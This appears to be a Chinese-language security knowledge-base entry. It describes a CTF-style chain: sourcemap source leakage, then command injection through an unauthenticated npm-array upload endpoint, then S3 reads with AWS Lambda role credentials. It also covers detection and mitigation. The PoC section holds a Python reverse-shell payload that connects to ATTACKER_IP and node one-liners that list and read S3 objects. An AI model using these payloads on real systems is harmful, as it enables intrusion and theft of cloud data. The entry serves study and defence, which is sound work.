---
id: web-nodejs-webpack-sourcemap-unauth-upload-npm-array-command-injection-lambda-s3
title: webpack 未关 sourcemap 泄露源码 + upload 接口未鉴权：npm 数组参数被 shell 拼接执行反引号命令注入拿 shell，AWS Lambda 内用 aws-sdk 角色凭证列桶读 S3 对象
type: scenario
domain: web
path: web/nodejs
technique: webpack-sourcemap-unauth-upload-npm-array-command-injection-lambda-s3
tags:
- nodejs
- webpack
- sourcemap
- command-injection
- npm
- aws
- lambda
- s3
- source-leak
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T20:40:02+08:00'
  notes: 已对照原文核对 sourcemap 泄露→/upload 未鉴权→npm 数组反引号命令注入→Lambda 内 aws-sdk 列桶读对象全链及 PoC。未验证点：原文未贴后端源码，npm install 拼接方式为按 PoC 反推；未复跑。
url: /docs/web/nodejs/web-nodejs-webpack-sourcemap-unauth-upload-npm-array-command-injection-lambda-s3/
draft: false
kb_aliases:
- sourcemap 泄露后端接口未鉴权
- npm 数组命令注入
- 反引号命令替换 npm 包名
- Lambda 内 aws-sdk 读 S3
- 上传接口 npm install 注入
- 云函数内直接调用 AWS API
---

## 一句话结论

前端 webpack 打包未关闭 sourcemap，可直接取回 `.js.map` 还原原始源码，从而看到后端 `/upload` 接口没有鉴权、请求体是一个 `npm` 包名数组；后端把该数组拼进 shell 命令（按 `npm install <用户输入的包名>` 的方式）执行，在数组第二项放反引号包裹的 `python -c ...` 即可命令替换拿到反向 shell；该后端恰跑在 AWS Lambda（云函数）上，函数自带执行角色临时凭证，直接用 `require('aws-sdk')` 的 `S3.listObjects` / `getObject` 就能列出同账号的 S3 桶并读出 flag。

## 原理

- **sourcemap 泄露源码**：webpack 默认可在 bundle 末尾写 `sourceMappingURL=` 指向 `.js.map`；发布时若未删除/未禁止访问 `.map` 文件，攻击者直接下载即可还原原始模块代码，得到后端接口路径、参数字段（如 `/upload` 的 `npm` 数组）——这是发现后面拿 RCE 的起点。
- **未鉴权接口**：还原出的源码显示 `/upload` 没有登录态/权限检查，可直接调用；请求体为 JSON `{"key": ..., "npm": [...]}`，其中 `npm` 是待安装的 npm 包名列表。
- **npm 数组参数命令注入**：后端执行安装时把用户提交的包名拼接进 shell 命令（如 `npm install jquery <第二项>`），shell 解析参数时反引号 `` `...` `` 做命令替换。第二项写成 `` `python -c "..."` ``，其中的 python 反向 shell 先被 shell 执行（`socket.connect` 攻击机端口、`os.dup2` 把 0/1/2 重定向到 socket、`subprocess.call(['/bin/sh','-i'])`），拿到函数进程权限的 shell。根因是数据进入 shell 解释器且无字符白名单；即使后端用 Node 的 child_process，只要以 shell 方式拼接（`shell: true` / `exec` / 字符串模板）就会成立。
- **AWS Lambda 内可用执行角色凭证**：Lambda 的执行角色通过环境变量（`AWS_ACCESS_KEY_ID`、`AWS_SECRET_ACCESS_KEY`、`AWS_SESSION_TOKEN`、`AWS_REGION` 等）向函数注入临时凭证，aws-sdk 的默认凭证链自动读取它们——因此在函数环境里 `new AWS.S3()` 不用任何额外泄露就能以函数角色权限调用云 API。原文在反弹 shell 中直接 `node -e 'const AWS = require("aws-sdk");const s3 = new AWS.S3();...'` 调 `listObjects({Bucket: ...})` 枚举桶、`getObject({Bucket, Key})` 读出桶内 flag。
- **为什么成立**：三段叠加——源码泄露暴露未鉴权接口与参数结构；接口把用户可控的包名数组交给 shell；运行环境（Lambda）的默认凭证链与过宽的 S3 权限让命令执行直接转化为云数据读取。这也是 Serverless 场景“进入函数后先枚举云 API 权限”的典型后利用思路。

## 触发条件

- 目标前端以 webpack 构建且遗留可访问的 sourcemap（`.js.map` / `sourceMappingURL`），可据此看到后端接口与参数结构。
- 存在未鉴权、可被外部调用的接口（原文 `/upload`），其请求体数组/字符串字段被拼进 `npm` 等 shell 命令执行（无类型/字符白名单）。
- 执行环境为 AWS Lambda 等带执行角色的云函数，函数角色对某 S3 桶有列举/读取权限。
- 攻击者可接收外连（反向 shell）或能用外带确认命令执行；Lambda 默认可出网。

## 利用步骤

1. 查看前端 bundle 末尾 `sourceMappingURL`，直接请求对应 `.js.map` 还原源码，找到 `/upload` 接口及其 `key`、`npm` 字段。
2. 启动监听（如 `nc -lvnp 19132`），直接 POST JSON：`{"key": "abcdefghiklmn123", "npm": ["jquery", "`python -c \"...reverse shell...\"`"]}`。
3. 命令替换执行 python 反向 shell，获得 Lambda 函数环境内的 shell。
4. 用 node 单行命令调 aws-sdk：`listObjects({Bucket:"TARGET_BUCKET"})` 枚举桶内对象，`getObject({Bucket:"TARGET_BUCKET", Key:"path/to/flag.txt"})` 读对象内容拿 flag。

## PoC

```python
import requests
data = {
    "key": "abcdefghiklmn123",
    "npm": ["jquery",
            '''`python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('ATTACKER_IP',19132));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(['/bin/sh','-i']);"`''']
}
requests.post('https://TARGET/upload', json=data)
```

```bash
# 反弹 shell 后（AWS Lambda 环境，aws-sdk 走环境变量里的执行角色凭证）
node -e 'const AWS=require("aws-sdk");const s3=new AWS.S3();s3.listObjects({Bucket:"TARGET_BUCKET"}).promise().then(r=>console.log(r))'
node -e 'const AWS=require("aws-sdk");const s3=new AWS.S3();s3.getObject({Bucket:"TARGET_BUCKET",Key:"path/to/flag.txt"}).promise().then(r=>console.log(r))'
```

## 变体与关联

- 同类 npm/包名安装参数命令注入的软件级案例：[[web-nodejs-pm2-module-name-install-command-injection]]（`spawn(npm install, {shell:true})`）、[[web-nodejs-strapi-plugin-install-command-injection]]（CVE-2019-19609，`execa` 经 `npm run` 的 `sh -c`）。
- 前端 JS/sourcemap 信息挖掘：库内 `pentest/recon` 的前端 JS 端点挖掘、JS 文件枚举类卡片。
- 云内凭证：Lambda 的执行角色凭证经环境变量注入，aws-sdk 默认链自动使用；容器场景（ECS/Fargate）元数据端点见 [[cloud-metadata-ecs-fargate-container-credential-env-endpoint]]；EC2 可走 IMDS（[[cloud-metadata-ssrf-imdsv1-iam-credential]]）。
- 变体：命令替换可换 `$(...)`；若后端用参数数组且 `shell: false` 则反引号无效，需另找注入点；无外连时可用 curl/wget 外带命令输出。

## 检测与防御

- 生产构建移除 sourcemap（关闭 devtool 的 source-map 输出，或部署侧禁止 `.map` 访问）。
- 所有内部接口做鉴权；禁止 shell 拼接用户输入，改用 `spawn`/`execFile` 参数数组（`shell: false`），并对 npm 包名做白名单正则（如 `^(@[a-z0-9-]+/)?[a-z0-9][a-z0-9._-]*$`）。
- 云侧最小权限：Lambda 执行角色只授予必要 S3 前缀/动作，敏感对象隔离到独立桶；限制函数出网（VPC）以增加外带难度。
- 检测：`/upload` 的 `npm` 数组元素出现反引号、`$(`、`;`、`|` 等元字符；函数进程出现非预期 outbound 连接；S3 `ListObjects`/`GetObject` 调用来源或频率异常。
